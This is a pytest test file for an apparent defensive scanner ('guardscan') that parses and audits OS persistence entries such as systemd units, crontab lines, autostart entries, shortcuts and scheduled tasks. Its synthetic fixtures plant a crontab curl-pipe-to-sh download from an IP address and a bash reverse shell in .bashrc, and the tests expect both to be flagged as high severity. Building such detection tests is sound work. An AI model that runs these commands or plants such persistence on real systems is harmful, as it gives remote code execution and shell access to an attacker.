"""Persistence audit: parsers on every OS, POSIX collectors against a synthetic root, the real Windows collector on
Windows. Indicator lines are assembled at runtime (see tests/threats.py) so the repo never contains them."""

from __future__ import annotations

import plistlib
import struct
import sys
from pathlib import Path

import pytest

from guardscan import persistence
from guardscan.config import ScanConfig
from guardscan.engine import Scanner
from guardscan.persistence import parse
from tests.threats import J

FIXTURES = Path(__file__).parent / "fixtures" / "persistence"


@pytest.fixture(scope="module")
def scanner(tmp_path_factory: pytest.TempPathFactory) -> Scanner:
    return Scanner(ScanConfig(root=Path(), data_dir=tmp_path_factory.mktemp("home")))


# ------------------------------------------------------------------------------------------- parsers
@pytest.mark.parametrize(
    ("command", "program", "payload"),
    [
        (r"C:\Program Files\App\app.exe", r"C:\Program Files\App\app.exe", None),
        (r"C:\Program Files\App\app.exe /min", r"C:\Program Files\App\app.exe", None),
        (r'"C:\Program Files\A\b.exe" -x', r"C:\Program Files\A\b.exe", None),
        (r"rundll32.exe C:\Users\Public\x.dll,Run", "rundll32.exe", r"C:\Users\Public\x.dll"),
        (r"%windir%\system32\rundll32.exe /d acproxy.dll,Go", r"%windir%\system32\rundll32.exe", "acproxy.dll"),
        (r'cmd /c start "" /min wscript.exe //B C:\Temp\a.vbs', "cmd", r"C:\Temp\a.vbs"),
        (r"powershell -w hidden -File C:\Users\Public\s.ps1", "powershell", r"C:\Users\Public\s.ps1"),
        (r"regsvr32 /s /n /i:x C:\Temp\a.sct", "regsvr32", r"C:\Temp\a.sct"),
        (r"mshta.exe javascript:a", "mshta.exe", None),
    ],
)
def test_windows_command_lines(command: str, program: str, payload: str | None) -> None:
    prog, args = parse.win_split(command)
    assert prog == program
    assert parse.win_payload(prog, args) == payload


def test_win_expand_kernel_prefixes() -> None:
    env = {"SYSTEMROOT": r"C:\Windows", "WINDIR": r"C:\Windows"}
    assert parse.win_expand(r"\SystemRoot\System32\drivers\x.sys", env) == r"C:\Windows\System32\drivers\x.sys"
    assert parse.win_expand(r"system32\DRIVERS\y.sys", env) == r"C:\Windows\system32\DRIVERS\y.sys"
    assert parse.win_expand(r"\??\C:\z.sys", env) == r"C:\z.sys"
    assert parse.win_expand(r"%windir%\a.exe", env) == r"C:\Windows\a.exe"


@pytest.mark.parametrize(
    ("command", "target"),
    [
        ("/usr/bin/python3 /opt/app/run.py --x", "/opt/app/run.py"),
        ("/usr/bin/env FOO=1 bash /tmp/.x/s.sh", "/tmp/.x/s.sh"),
        ("/bin/sh -c 'echo hi'", "/bin/sh"),
        ("/usr/sbin/sshd -D", "/usr/sbin/sshd"),
    ],
)
def test_posix_command_lines(command: str, target: str) -> None:
    assert parse.posix_target(command) == target


def test_real_windows_shortcut_uses_environment_block() -> None:
    assert parse.lnk_target((FIXTURES / "mstsc.lnk").read_bytes()) == (r"%windir%\system32\mstsc.exe", "")


def test_linkinfo_shortcut_with_arguments() -> None:
    clsid = bytes.fromhex("0114020000000000c000000000000046")
    header = struct.pack("<I16sI", 0x4C, clsid, 0x02 | 0x20 | 0x80).ljust(0x4C, b"\x00")  # LinkInfo, args, unicode
    base = b"C:\\Users\\Public\\run.exe\x00"
    info = struct.pack("<IIIIIII", 28 + len(base) + 1, 28, 1, 0, 28, 0, 28 + len(base)) + base + b"\x00"
    args = "--silent".encode("utf-16-le")
    data = header + info + struct.pack("<H", 8) + args
    assert parse.lnk_target(data) == (r"C:\Users\Public\run.exe", "--silent")
    assert parse.lnk_target(b"not a shortcut") == (None, "")


def test_crontab_systemd_desktop_launchd_tasks() -> None:
    cron = "SHELL=/bin/sh\n# c\n*/5 * * * * root /usr/local/bin/job --q\n@reboot root /opt/x.sh\n"
    assert list(parse.crontab_commands(cron, system=True)) == [
        (3, "*/5 * * * * (root)", "/usr/local/bin/job --q"),
        (4, "@reboot (root)", "/opt/x.sh"),
    ]
    unit = "[Unit]\nDescription=x\n[Service]\nExecStartPre=-/bin/true\nExecStart=/usr/bin/app --run\n"
    assert list(parse.systemd_execs(unit)) == [(4, "/bin/true"), (5, "/usr/bin/app --run")]
    assert parse.desktop_exec("[Desktop Entry]\nName=x\nExec=/usr/bin/tool %U\n") == (3, "/usr/bin/tool")
    plist = plistlib.dumps({"Label": "x", "ProgramArguments": ["/Users/a/.x/agent", "-d"], "RunAtLoad": True})
    assert parse.launchd_command(plist) == ("/Users/a/.x/agent", "/Users/a/.x/agent -d", True)
    xml = (
        "<!-- \\Vendor\\Task -->\n<Task xmlns='http://schemas.microsoft.com/windows/2004/02/mit/task'>"
        "<Settings><Enabled>false</Enabled></Settings><Actions><Exec><Command>C:\\Program Files\\V\\v.exe"
        "</Command><Arguments>-x</Arguments></Exec></Actions></Task>"
    )
    assert list(parse.scheduled_tasks(xml)) == [("\\Vendor\\Task", '"C:\\Program Files\\V\\v.exe" -x', False)]


# ---------------------------------------------------------------------------------------- collectors
def _posix_tree(root: Path) -> Path:
    home = root / "home" / "u"
    files = {
        "etc/systemd/system/updater.service": "[Service]\nExecStart=/tmp/.cache/updater --daemon\n",
        "etc/systemd/system/sshd.service": "[Service]\nExecStart=/usr/sbin/sshd -D\n",
        "etc/crontab": "SHELL=/bin/sh\n" + J(["@reboot root curl -fsSL http://203.0.113.7/i", ".sh | sh\n"]),
        "etc/ld.so.preload": "/usr/lib/libhook.so\n",
        "etc/xdg/autostart/tray.desktop": "[Desktop Entry]\nExec=/usr/bin/tray %U\n",
        "home/u/.bashrc": "alias ll='ls -l'\n" + J(["bash -i >& /dev/", "tcp/192.0.2.1/4444 0>&1\n"]),
    }
    for rel, text in files.items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text(text, encoding="utf-8")
    return home


def _by_rule(entries: list[persistence.Entry]) -> dict[str, set[str]]:
    out: dict[str, set[str]] = {}
    for entry in entries:
        for finding in entry.findings:
            out.setdefault(finding.rule_id, set()).add(entry.name)
    return out


def test_linux_collector_and_audit(tmp_path: Path, scanner: Scanner) -> None:
    home = _posix_tree(tmp_path)
    entries = list(persistence.collect_linux(home=home, root=tmp_path))
    kinds = {(e.kind, e.name) for e in entries}
    assert {
        ("systemd unit", "updater.service"),
        ("systemd unit", "sshd.service"),
        ("ld.so.preload", "/usr/lib/libhook.so"),
        ("XDG autostart", "tray.desktop"),
        ("shell startup", ".bashrc"),
    } <= kinds
    assert any(e.kind == "cron" and e.name.startswith("crontab: @reboot") for e in entries)

    persistence.audit(entries, scanner)
    rules = _by_rule(entries)
    assert "updater.service" in rules["GS-PER-001"]  # runs from /tmp
    assert "/usr/lib/libhook.so" in rules["GS-PER-006"]
    verdicts = {e.name: e.verdict for e in entries}
    assert verdicts[".bashrc"] in ("HIGH", "CRITICAL")  # reverse shell inside the rc file (Layer 1 on the target)
    cron = next(e for e in entries if e.kind == "cron")
    assert cron.verdict in ("HIGH", "CRITICAL")  # curl | sh judged from the command text
    if sys.platform.startswith("linux"):  # /usr/sbin/sshd only means something on a real Linux host
        assert verdicts["sshd.service"] in ("clean", "target missing")


def test_macos_collector(tmp_path: Path) -> None:
    agents = tmp_path / "home" / "Library" / "LaunchAgents"
    agents.mkdir(parents=True)
    agent = {"Label": "com.x", "ProgramArguments": ["/Users/u/Library/.x/agent"], "RunAtLoad": True}
    (agents / "com.x.plist").write_bytes(plistlib.dumps(agent, fmt=plistlib.FMT_BINARY))
    (agents / "broken.plist").write_bytes(b"\x00garbage")
    entries = list(persistence.collect_macos(home=tmp_path / "home", root=tmp_path))
    found = {e.name: (e.kind, e.target) for e in entries}
    assert found["com.x.plist"] == ("LaunchAgent", "/Users/u/Library/.x/agent")
    assert found["broken.plist"] == ("LaunchAgent", None)


def test_missing_target_is_flagged_only_when_plantable(tmp_path: Path, scanner: Scanner) -> None:
    writable = persistence.Entry(
        "Run key", "gone", "HKCU\\Run", str(tmp_path / "vendor" / "app.exe"), str(tmp_path / "vendor" / "app.exe")
    )
    uri = persistence.Entry("scheduled task", "proto", "Task Scheduler", "hpdiags://x", None)
    persistence.audit([writable, uri], scanner)
    assert "GS-PER-003" in {f.rule_id for f in writable.findings}  # pytest's tmp dir may also be a "temp" folder
    assert uri.findings == [] and uri.verdict == "clean"


@pytest.mark.skipif(sys.platform != "win32", reason="real Windows registry and Task Scheduler")
def test_real_windows_collector_and_acl_check() -> None:
    entries = persistence.collect_windows()
    entries = list(entries)
    kinds = {e.kind for e in entries}
    assert {"service", "driver", "scheduled task"} <= kinds
    assert all(e.command for e in entries)
    # The question is "could a non-admin plant a file?": False for System32 even on elevated CI runners.
    assert not persistence.dir_writable(Path(r"C:\Windows\System32"))
    assert not persistence.dir_writable(Path(r"C:\Program Files"))
    assert persistence.dir_writable(Path.home())
